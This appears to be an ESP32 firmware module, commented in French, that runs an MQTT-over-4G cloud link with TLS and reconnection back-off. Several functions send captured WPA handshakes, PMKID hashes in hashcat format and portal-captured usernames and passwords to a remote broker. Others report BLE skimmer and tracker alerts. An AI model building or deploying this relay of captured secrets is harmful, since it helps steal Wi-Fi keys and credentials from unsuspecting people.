#include <inttypes.h>
#include <stdbool.h>
#include <stdio.h>      // snprintf (MAC du PMKID)
#include <string.h>     // strerror
#include "esp_check.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "cJSON.h"
#include "diag.h"
#include "cloud.h"
#include "cloud_priv.h"
#include "scanners.h"

// G-08 / F11-06 : broker vérifié par la CA locale (components/cloud/certs/ca.crt), embarquée dans
// l'image par EMBED_TXTFILES (certs/ca.crt, générée par server/setup.sh, jamais versionnée).
// Sans ce fichier, CMakeLists.txt laisse le code sur le bundle de CA d'ESP-IDF.
#if CONFIG_APP_MQTT_TLS
#include "esp_crt_bundle.h"
#ifdef CLOUD_EMBED_CA
extern const uint8_t ca_crt_start[] asm("_binary_ca_crt_start");
extern const uint8_t ca_crt_end[] asm("_binary_ca_crt_end");
#endif
#endif

// F11 : client MQTT par-dessus PPP. esp-mqtt gère TCP, keepalive, reconnexion et outbox dans sa
// propre tâche ; on ne fait que réagir aux événements. Le handler tourne dans la tâche MQTT, dont
// la pile est en PSRAM (CONFIG_MQTT_TASK_STACK_ON_EXTERNAL_MEMORY) : ni commande AT, ni attente,
// ni écriture flash/NVS ici (cache désactivé pendant une écriture flash -> PSRAM inaccessible).

static const char *TAG = "cloud";

esp_mqtt_client_handle_t g_mqtt;
EventGroupHandle_t s_eg;
static volatile uint32_t s_connects, s_disconnects;     // F11-07

// ---------------------------------------------------------------------------
// F4/F11 : back-off de reconnexion. esp-mqtt réessayait toutes les 10 s : pendant une panne 4G,
// chaque tentative écrit une rafale de lignes esp-tls/transport (« Host is unreachable ») qui
// noie le journal utile et recharge inutilement UART/PPP. La reconnexion automatique d'esp-mqtt
// est conservée, mais pilotée par ce minuteur : 10 s, 30 s, puis 60 s tant que l'échec est un
// échec de transport ; tout revient à 10 s dès qu'une connexion aboutit. Une seule ligne W par
// palier (jamais une par tentative). Aucune écriture NVS/Flash ici : on tourne dans la tâche MQTT.
// ---------------------------------------------------------------------------

static const int s_retry_delay_s[] = {
    MQTT_BACKOFF_FIRST_S, MQTT_BACKOFF_SECOND_S, MQTT_BACKOFF_MAX_S,
};
#define RETRY_STEPS ((unsigned)(sizeof s_retry_delay_s / sizeof s_retry_delay_s[0]))

static esp_timer_handle_t s_retry_timer;
static unsigned s_retry_step;                    // palier courant
static unsigned s_retry_logged = RETRY_STEPS;    // palier déjà journalisé (RETRY_STEPS : aucun)
static uint32_t s_retry_fails;                   // échecs consécutifs depuis la dernière connexion
static bool s_retry_transport = true;            // dernier échec = transport (lien mort)
static bool s_retry_detail;                      // un événement ERROR a fourni le détail TCP
static int s_last_tls_err;                       // copie du dernier échec (ligne de palier)
static int s_last_sock_errno;

#define PUBACK_RING 8
static volatile int s_puback[PUBACK_RING] = {-1, -1, -1, -1, -1, -1, -1, -1};
static volatile unsigned s_puback_pos;

esp_err_t cloud_publish_job_state(const char *job, esp_err_t err)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "job");
    cJSON_AddStringToObject(o, "job", job != NULL ? job : "?");
    cJSON_AddBoolToObject(o, "ok", err == ESP_OK);
    cJSON_AddStringToObject(o, "err", esp_err_to_name(err));
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    cJSON_free(body);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

esp_err_t cloud_publish_handshake(const char *bssid, const char *ssid, const char *sta, const char *hash)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "handshake");
    cJSON_AddStringToObject(o, "bssid", bssid != NULL ? bssid : "");
    cJSON_AddStringToObject(o, "ssid", ssid != NULL ? ssid : "");
    cJSON_AddStringToObject(o, "sta", sta != NULL ? sta : "");
    cJSON_AddStringToObject(o, "hash", hash != NULL ? hash : "");
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    cJSON_free(body);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

esp_err_t cloud_publish_capture(const char *ssid, const char *user, const char *pass)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "capture");
    cJSON_AddStringToObject(o, "ssid", ssid != NULL ? ssid : "");
    cJSON_AddStringToObject(o, "user", user != NULL ? user : "");
    cJSON_AddStringToObject(o, "pass", pass != NULL ? pass : "");
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    cJSON_free(body);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

esp_err_t cloud_publish_ack_json(const char *body)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    if (body == NULL || body[0] == '\0') {
        return ESP_ERR_INVALID_ARG;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

static void fmt_mac(char *b, size_t n, const uint8_t addr[6])
{
    snprintf(b, n, "%02x:%02x:%02x:%02x:%02x:%02x", (unsigned)addr[0], (unsigned)addr[1],
             (unsigned)addr[2], (unsigned)addr[3], (unsigned)addr[4], (unsigned)addr[5]);
}

esp_err_t cloud_publish_ble_alerts(void)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    ble_alerts_t a;
    ble_match_alerts(&a);
    if (a.suspects == 0) {
        return ESP_OK;                      // aucune signature connue : rien à publier
    }
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "ble_alerts");
    cJSON_AddStringToObject(o, "mode", BLE_ALERT_STRICT ? "strict" : "large");
    cJSON_AddBoolToObject(o, "certain", false);        // un skimmer reste une hypothèse
    cJSON_AddNumberToObject(o, "suspects", a.suspects);
    cJSON_AddNumberToObject(o, "skimmer", a.count[BLE_MATCH_SKIMMER]);
    cJSON_AddNumberToObject(o, "airtag", a.count[BLE_MATCH_AIR_TAG]);
    cJSON_AddNumberToObject(o, "tag", a.count[BLE_MATCH_SMART_TAG]);
    cJSON_AddNumberToObject(o, "hid", a.count[BLE_MATCH_HID]);
    cJSON *ex = cJSON_AddArrayToObject(o, "ex");
    for (uint8_t i = 0; ex != NULL && i < a.n_examples; i++) {
        cJSON *e = cJSON_CreateObject();
        if (e == NULL) {
            break;
        }
        char mac[18];
        fmt_mac(mac, sizeof mac, a.ex[i].addr);
        cJSON_AddStringToObject(e, "k", ble_match_str(a.ex[i].kind));
        cJSON_AddStringToObject(e, "addr", mac);
        cJSON_AddNumberToObject(e, "rssi", a.ex[i].rssi);
        cJSON_AddStringToObject(e, "name", a.ex[i].name);
        cJSON_AddItemToArray(ex, e);
    }
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    size_t len = strlen(body);
    if (len > BLE_ALERT_MSG_MAX) {                     // message borné : on préfère ne rien dire
        ESP_LOGW(TAG, "alertes BLE non publiées : %u o > %d", (unsigned)len, BLE_ALERT_MSG_MAX);
        cJSON_free(body);
        return ESP_ERR_INVALID_SIZE;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ext"), body, (int)len, 1, 0);
    cJSON_free(body);
    if (mid < 0) {
        return ESP_FAIL;
    }
    ESP_LOGI(TAG, "alertes BLE : %u appareil(s) classé(s) (%s), %u o sur ext", a.suspects,
             BLE_ALERT_STRICT ? "strict" : "large", (unsigned)len);
    return ESP_OK;
}

esp_err_t cloud_publish_pmkid(const uint8_t bssid[6], const char *ssid, const char *hc22000,
                              bool found)
{
    if (g_mqtt == NULL) {
        return ESP_ERR_INVALID_STATE;
    }
    char mac[18];                       // "aa:bb:cc:dd:ee:ff" + NUL
    snprintf(mac, sizeof mac, "%02x:%02x:%02x:%02x:%02x:%02x",
             (unsigned)bssid[0], (unsigned)bssid[1], (unsigned)bssid[2],
             (unsigned)bssid[3], (unsigned)bssid[4], (unsigned)bssid[5]);
    cJSON *o = cJSON_CreateObject();
    if (o == NULL) {
        return ESP_ERR_NO_MEM;
    }
    cJSON_AddStringToObject(o, "cmd", "pmkid");
    cJSON_AddBoolToObject(o, "ok", found);
    cJSON_AddStringToObject(o, "bssid", mac);
    cJSON_AddStringToObject(o, "ssid", ssid != NULL ? ssid : "");
    cJSON_AddStringToObject(o, "hc22000", hc22000 != NULL ? hc22000 : "");
    char *body = cJSON_PrintUnformatted(o);
    cJSON_Delete(o);
    if (body == NULL) {
        return ESP_ERR_NO_MEM;
    }
    int mid = esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), body, (int)strlen(body), 1, 0);
    cJSON_free(body);
    return mid < 0 ? ESP_FAIL : ESP_OK;
}

bool cloud_puback_seen(int mid)
{
    for (int i = 0; i < PUBACK_RING; i++) {
        if (s_puback[i] == mid) {
            return true;
        }
    }
    return false;
}

static void log_error(const esp_mqtt_error_codes_t *eh)
{
    if (eh == NULL) {
        ESP_LOGE(TAG, "erreur sans détail");
        return;
    }
    switch (eh->error_type) {
    case MQTT_ERROR_TYPE_TCP_TRANSPORT:
        ESP_LOGE(TAG, "transport (TCP) : esp_tls=0x%x (%s), errno=%d (%s)",
                 eh->esp_tls_last_esp_err, esp_err_to_name(eh->esp_tls_last_esp_err),
                 eh->esp_transport_sock_errno, strerror(eh->esp_transport_sock_errno));
        break;
    case MQTT_ERROR_TYPE_CONNECTION_REFUSED:
        // 1 protocole, 2 identifiant client rejeté, 3 serveur indisponible, 4 identifiants, 5 non autorisé
        ESP_LOGE(TAG, "refusé par le broker : code %d%s", eh->connect_return_code,
                 eh->connect_return_code == MQTT_CONNECTION_REFUSE_BAD_USERNAME ||
                 eh->connect_return_code == MQTT_CONNECTION_REFUSE_NOT_AUTHORIZED
                 ? " (identifiants MQTT_USER/MQTT_PASS de secrets.h ?)" : "");
        break;
    default:
        ESP_LOGE(TAG, "erreur type %d", eh->error_type);
        break;
    }
}

// Réveille esp-mqtt quand le palier de back-off est écoulé (client en attente de reconnexion).
static void retry_timer_cb(void *arg)
{
    (void)arg;
    esp_err_t err = esp_mqtt_client_reconnect(g_mqtt);
    if (err != ESP_OK) {
        ESP_LOGD(TAG, "relance MQTT ignorée (%s) : client pas en attente de reconnexion",
                 esp_err_to_name(err));
    }
}

static void on_mqtt(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    (void)arg; (void)base;
    esp_mqtt_event_handle_t e = data;
    switch ((esp_mqtt_event_id_t)id) {
    case MQTT_EVENT_CONNECTED:
        s_connects++;
        // Retour à la normale : paliers et compteurs remis à zéro, nouvel essai à 10 s si ça recoupe.
        if (s_retry_fails != 0) {
            ESP_LOGI(TAG, "reconnexion au broker après %" PRIu32 " échec(s) : intervalle ramené à %d s",
                     s_retry_fails, MQTT_BACKOFF_FIRST_S);
        }
        s_retry_fails = 0;
        s_retry_step = 0;
        s_retry_logged = RETRY_STEPS;
        s_retry_transport = true;
        s_retry_detail = false;
        if (s_retry_timer != NULL) {
            esp_timer_stop(s_retry_timer);          // minuteur déjà écoulé : ESP_ERR_INVALID_STATE
        }
        xEventGroupSetBits(s_eg, BIT_CONNECTED);
        // F11-02 : à CHAQUE connexion (la session n'est pas persistante) ; non bloquant, part dans l'outbox.
        esp_mqtt_client_publish(g_mqtt, TOPIC("status"), "online", 0, 1, 1);
        esp_mqtt_client_subscribe(g_mqtt, TOPIC("cmd"), 1);
        ESP_LOGI(TAG, "connecté au broker (n°%" PRIu32 ") : online publié, abonné à " TOPIC("cmd"),
                 s_connects);
        diag_print_mem("mqtt");
        break;
    case MQTT_EVENT_DISCONNECTED: {
        s_disconnects++;
        xEventGroupClearBits(s_eg, BIT_CONNECTED);
        s_retry_fails++;
        if (!s_retry_transport) {
            s_retry_step = 0;                       // refus explicite du broker : rien à espacer
        }
        int delay_s = s_retry_delay_s[s_retry_step];
        bool new_step = s_retry_step != s_retry_logged;
        if (new_step) {
            s_retry_logged = s_retry_step;
        }
        if (s_retry_step < RETRY_STEPS - 1) {
            s_retry_step++;                         // 10 s -> 30 s -> 60 s, puis 60 s
        }
        if (new_step) {
            if (s_retry_transport && s_retry_detail) {
                ESP_LOGW(TAG, "broker injoignable (n°%" PRIu32 ", échec %" PRIu32 ") : esp_tls=0x%x "
                         "(%s), errno=%d (%s), nouvel essai dans %d s (palier %u/%u)",
                         s_disconnects, s_retry_fails, s_last_tls_err, esp_err_to_name(s_last_tls_err),
                         s_last_sock_errno, strerror(s_last_sock_errno), delay_s, s_retry_logged + 1,
                         RETRY_STEPS);
            } else {
                ESP_LOGW(TAG, "broker injoignable (n°%" PRIu32 ", échec %" PRIu32 ") : %s, nouvel "
                         "essai dans %d s (palier %u/%u)", s_disconnects, s_retry_fails,
                         s_retry_transport ? "lien perdu sans détail TCP"
                                           : "connexion refusée par le broker",
                         delay_s, s_retry_logged + 1, RETRY_STEPS);
            }
        } else {
            ESP_LOGD(TAG, "toujours injoignable (n°%" PRIu32 ") : nouvel essai dans %d s",
                     s_disconnects, delay_s);
        }
        s_retry_transport = true;                   // prochain échec présumé transport (lien mort)
        s_retry_detail = false;
        if (s_retry_timer != NULL) {
            esp_timer_stop(s_retry_timer);
            if (esp_timer_start_once(s_retry_timer, (uint64_t)delay_s * 1000000) != ESP_OK) {
                ESP_LOGW(TAG, "minuteur de reconnexion indisponible : essai dans %d s perdu", delay_s);
            }
        }
        break;
    }
    case MQTT_EVENT_SUBSCRIBED:
        ESP_LOGD(TAG, "abonnement confirmé (msg %d)", e->msg_id);
        break;
    case MQTT_EVENT_PUBLISHED:                              // PUBACK d'un message QoS 1 (F12)
        s_puback[s_puback_pos++ % PUBACK_RING] = e->msg_id;
        xEventGroupSetBits(s_eg, BIT_PUBACK);
        break;
    case MQTT_EVENT_DATA:
        ESP_LOGD(TAG, "reçu %.*s : %d o", e->topic_len, e->topic, e->total_data_len);
        commands_on_data(e);                                    // F13 (seul abonnement : cmd)
        break;
    case MQTT_EVENT_ERROR:
        // Transport : une seule ligne par palier (voir DISCONNECTED) au lieu d'une par tentative.
        if (e->error_handle != NULL && e->error_handle->error_type == MQTT_ERROR_TYPE_TCP_TRANSPORT) {
            s_retry_transport = true;
            s_retry_detail = true;
            s_last_tls_err = e->error_handle->esp_tls_last_esp_err;
            s_last_sock_errno = e->error_handle->esp_transport_sock_errno;
            ESP_LOGD(TAG, "transport (TCP) : esp_tls=0x%x (%s), errno=%d (%s)", s_last_tls_err,
                     esp_err_to_name(s_last_tls_err), s_last_sock_errno, strerror(s_last_sock_errno));
            break;
        }
        s_retry_transport = false;                  // refus du broker : pas d'espacement, mais visible
        log_error(e->error_handle);
        break;
    default:
        break;
    }
}

esp_err_t cloud_start(void)
{
    ESP_RETURN_ON_ERROR(cloud_queue_init(), TAG, "file des sessions");   // F12 : avant session_start()
    s_eg = xEventGroupCreate();
    ESP_RETURN_ON_FALSE(s_eg, ESP_ERR_NO_MEM, TAG, "event group");
    const esp_timer_create_args_t tcfg = { .callback = retry_timer_cb, .name = "mqtt_retry" };
    ESP_RETURN_ON_ERROR(esp_timer_create(&tcfg, &s_retry_timer), TAG, "minuteur de reconnexion");
    const esp_mqtt_client_config_t cfg = {
        .broker.address.uri = MQTT_URI,
#if CONFIG_APP_MQTT_TLS
        // Certificat du broker vérifié : chaîne complète CA -> serveur, et nom d'hôte (SAN du
        // certificat : IP du VPS et nom DNS, voir server/setup.sh).
#ifdef CLOUD_EMBED_CA
        .broker.verification.certificate = (const char *)ca_crt_start,
        .broker.verification.certificate_len = (size_t)(ca_crt_end - ca_crt_start),
#else
        .broker.verification.crt_bundle_attach = esp_crt_bundle_attach,
#endif
#endif
        .credentials.client_id = DEVICE_ID,                 // unique sur le broker (F11-01)
#ifdef MQTT_USER
        .credentials.username = MQTT_USER,                  // secrets.h, hors dépôt
        .credentials.authentication.password = MQTT_PASS,
#endif
        .session.keepalive = MQTT_KEEPALIVE_S,
        .session.disable_clean_session = false,             // session non persistante (cmd hors ligne perdue)
        .session.last_will = {                              // F11-03
            .topic = TOPIC("status"), .msg = "offline", .msg_len = 7, .qos = 1, .retain = 1,
        },
        .network.reconnect_timeout_ms = MQTT_RECONNECT_MS,
        .network.disable_auto_reconnect = true,             // F4/F11 : paliers pilotés par retry_timer_cb
        .network.timeout_ms = MQTT_NET_TIMEOUT_MS,
        .session.message_retransmit_timeout = MQTT_RETRANSMIT_MS, // 1 s par défaut : doublons sur 4G lente
        .buffer.size = 2048,
        .buffer.out_size = MSG_MAX_BYTES + 256,             // un message WiGLE complet (F12)
    };
    g_mqtt = esp_mqtt_client_init(&cfg);
    ESP_RETURN_ON_FALSE(g_mqtt, ESP_ERR_NO_MEM, TAG, "esp_mqtt_client_init");
    ESP_RETURN_ON_ERROR(esp_mqtt_client_register_event(g_mqtt, MQTT_EVENT_ANY, on_mqtt, NULL), TAG, "event");
    ESP_RETURN_ON_ERROR(esp_mqtt_client_start(g_mqtt), TAG, "start");
#ifdef MQTT_USER
    ESP_LOGI(TAG, "client MQTT démarré : %s, id %s, utilisateur %s", MQTT_URI, DEVICE_ID, MQTT_USER);
#else
    ESP_LOGW(TAG, "client MQTT démarré SANS identifiants (MQTT_USER absent de secrets.h) : %s", MQTT_URI);
#endif
#if CONFIG_APP_MQTT_TLS
#ifdef CLOUD_EMBED_CA
    ESP_LOGI(TAG, "TLS actif : certificat du broker vérifié par la CA embarquée (certs/ca.crt)");
#else
    ESP_LOGW(TAG, "TLS actif SANS CA embarquée (certs/ca.crt absent) : vérification par le bundle "
             "d'ESP-IDF, un broker à CA locale sera refusé");
#endif
#endif
    return cloud_task_start();                                  // F12 : envoi des sessions
}

esp_err_t cloud_restart(void)
{
    ESP_RETURN_ON_FALSE(g_mqtt, ESP_ERR_INVALID_STATE, TAG, "client non créé");
    if (s_retry_timer != NULL) {
        esp_timer_stop(s_retry_timer);                          // relance immédiate, hors palier
    }
    s_retry_step = 0;
    s_retry_logged = RETRY_STEPS;
    s_retry_fails = 0;
    s_retry_transport = true;
    s_retry_detail = false;
    esp_mqtt_client_stop(g_mqtt);                               // efface aussi BIT_CONNECTED (DISCONNECTED)
    xEventGroupClearBits(s_eg, BIT_CONNECTED);
    return esp_mqtt_client_start(g_mqtt);
}

bool cloud_is_connected(void)
{
    return s_eg != NULL && (xEventGroupGetBits(s_eg) & BIT_CONNECTED) != 0;
}

void cloud_get_stats(uint32_t *connects, uint32_t *disconnects)
{
    if (connects) *connects = s_connects;
    if (disconnects) *disconnects = s_disconnects;
}
